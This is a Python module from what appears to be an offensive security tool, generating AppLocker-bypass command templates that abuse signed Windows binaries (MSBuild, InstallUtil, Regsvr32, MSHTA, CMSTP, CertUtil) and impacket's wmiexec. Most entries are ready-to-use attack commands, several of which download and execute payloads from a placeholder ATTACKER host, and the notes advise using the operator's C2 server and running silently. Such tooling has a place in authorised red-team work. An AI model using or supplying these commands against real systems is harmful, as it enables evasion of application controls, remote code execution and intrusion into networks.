"""LOLBIN bypass command generators for AppLocker evasion."""

from __future__ import annotations

from gatekeeper.analyser.models import PolicyFinding


def _msbuild_commands(finding: PolicyFinding) -> list[dict]:
    """MSBuild.exe inline C# task execution."""
    return [
        {
            "title": "MSBuild Inline Task Execution",
            "description": "Compile and execute C# code via MSBuild XML project file",
            "command": (
                '# 1. Create payload.xml with inline C# task\n'
                '# Save the following as payload.xml in a writable directory:\n'
                '<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">\n'
                '  <Target Name="Execute">\n'
                '    <Exec Command="calc.exe" />\n'
                '  </Target>\n'
                '</Project>\n\n'
                '# 2. Execute via MSBuild\n'
                'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe payload.xml'
            ),
            "notes": [
                "MSBuild can execute arbitrary C# inline tasks",
                "Works with .NET Framework v4.0 on most systems",
                "Use Framework (32-bit) or Framework64 (64-bit)",
            ],
        },
    ]


def _installutil_commands(finding: PolicyFinding) -> list[dict]:
    """InstallUtil.exe uninstall handler execution."""
    return [
        {
            "title": "InstallUtil Uninstall Bypass",
            "description": "Execute code via InstallUtil /U with custom uninstall handler",
            "command": (
                '# 1. Compile a .NET assembly with [RunInstaller(true)] class\n'
                '# containing an Uninstall() override with your payload\n\n'
                '# 2. Execute via InstallUtil\n'
                'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\InstallUtil.exe '
                '/logfile= /LogToConsole=false /U payload.dll'
            ),
            "notes": [
                "The /U flag triggers the Uninstall() method",
                "/logfile= and /LogToConsole=false suppress output",
            ],
        },
    ]


def _regsvr32_commands(finding: PolicyFinding) -> list[dict]:
    """Regsvr32.exe scriptlet execution."""
    return [
        {
            "title": "Regsvr32 Scriptlet Execution (Local)",
            "description": "Execute a local SCT scriptlet file via Regsvr32",
            "command": (
                '# Execute local scriptlet\n'
                'regsvr32 /s /n /u /i:payload.sct scrobj.dll'
            ),
            "notes": [
                "Regsvr32 can load COM scriptlets (.sct files)",
                "/s = silent, /n = no DllRegisterServer, /u = unregister",
            ],
        },
        {
            "title": "Regsvr32 Remote Scriptlet (Squiblydoo)",
            "description": "Fetch and execute a remote SCT scriptlet via Regsvr32",
            "command": (
                '# Execute remote scriptlet (Squiblydoo)\n'
                'regsvr32 /s /n /u /i:http://ATTACKER/payload.sct scrobj.dll'
            ),
            "notes": [
                "Downloads and executes the scriptlet from a remote URL",
                "Bypasses both AppLocker and network-based proxy inspection",
                "Replace ATTACKER with your C2/hosting server",
            ],
        },
    ]


def _mshta_commands(finding: PolicyFinding) -> list[dict]:
    """MSHTA.exe HTA/JavaScript execution."""
    return [
        {
            "title": "MSHTA Inline JavaScript",
            "description": "Execute JavaScript directly via MSHTA",
            "command": (
                'mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run '
                '""calc.exe"", 0:close")'
            ),
            "notes": [
                "MSHTA can execute VBScript/JavaScript inline",
                "Also supports remote HTA files: mshta http://ATTACKER/payload.hta",
            ],
        },
    ]


def _cmstp_commands(finding: PolicyFinding) -> list[dict]:
    """CMSTP.exe INF-based command execution."""
    return [
        {
            "title": "CMSTP INF Execution",
            "description": "Execute commands via CMSTP connection profile INF file",
            "command": (
                '# 1. Create payload.inf:\n'
                '[version]\n'
                'Signature=$chicago$\n'
                'AdvancedINF=2.5\n'
                '[DefaultInstall_SingleUser]\n'
                'UnRegisterOCXs=UnRegisterOCXSection\n'
                '[UnRegisterOCXSection]\n'
                '%11%\\scrobj.dll,NI,http://ATTACKER/payload.sct\n'
                '[Strings]\n'
                'AppAct = "SOFTWARE\\Microsoft\\Connection Manager"\n'
                'ServiceName="Payload"\n'
                'ShortSvcName="Payload"\n\n'
                '# 2. Execute\n'
                'cmstp.exe /ni /s payload.inf'
            ),
            "notes": [
                "CMSTP installs Connection Manager profiles",
                "/ni = no UI, /s = silent",
                "Can also fetch SCT scriptlets remotely",
            ],
        },
    ]


def _certutil_commands(finding: PolicyFinding) -> list[dict]:
    """CertUtil.exe download and decode chain."""
    return [
        {
            "title": "CertUtil Download & Decode",
            "description": "Use CertUtil to download and decode a payload",
            "command": (
                '# Download payload\n'
                'certutil -urlcache -split -f http://ATTACKER/payload.b64 '
                'C:\\Windows\\Tasks\\payload.b64\n\n'
                '# Decode from Base64\n'
                'certutil -decode C:\\Windows\\Tasks\\payload.b64 '
                'C:\\Windows\\Tasks\\payload.exe\n\n'
                '# Execute\n'
                'C:\\Windows\\Tasks\\payload.exe'
            ),
            "notes": [
                "CertUtil is a legitimate certificate management tool",
                "Supports URL download and Base64 encode/decode",
                "Stage to a writable directory (C:\\Windows\\Tasks)",
            ],
        },
    ]


def _lolbin_linux(finding: PolicyFinding) -> list[dict]:
    """Remote LOLBIN execution via impacket tools."""
    domain = finding.domain
    return [
        {
            "title": "Remote LOLBIN Execution via WMI",
            "description": "Execute LOLBINs remotely via impacket wmiexec",
            "command": (
                f'# MSBuild remote execution\n'
                f'wmiexec.py DOMAIN/user:pass@TARGET '
                f'"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe '
                f'\\\\ATTACKER\\share\\payload.xml"\n\n'
                f'# CertUtil remote download\n'
                f'wmiexec.py DOMAIN/user:pass@TARGET '
                f'"certutil -urlcache -split -f http://ATTACKER/payload.exe '
                f'C:\\Windows\\Tasks\\payload.exe"'
            ),
            "notes": [
                "Replace DOMAIN/user:pass@TARGET with valid credentials",
                "Replace ATTACKER with your hosting server",
                "Can also use smbexec.py or atexec.py",
            ],
        },
    ]


def _lolbin_windows(finding: PolicyFinding) -> list[dict]:
    """All local LOLBIN execution commands."""
    steps = []
    steps.extend(_msbuild_commands(finding))
    steps.extend(_installutil_commands(finding))
    steps.extend(_regsvr32_commands(finding))
    steps.extend(_mshta_commands(finding))
    steps.extend(_cmstp_commands(finding))
    steps.extend(_certutil_commands(finding))
    return steps


# Registry mapping commands_key to generator functions
LOLBIN_COMMANDS = {
    "lolbin_linux": _lolbin_linux,
    "lolbin_windows": _lolbin_windows,
    "lolbin": _lolbin_windows,
}
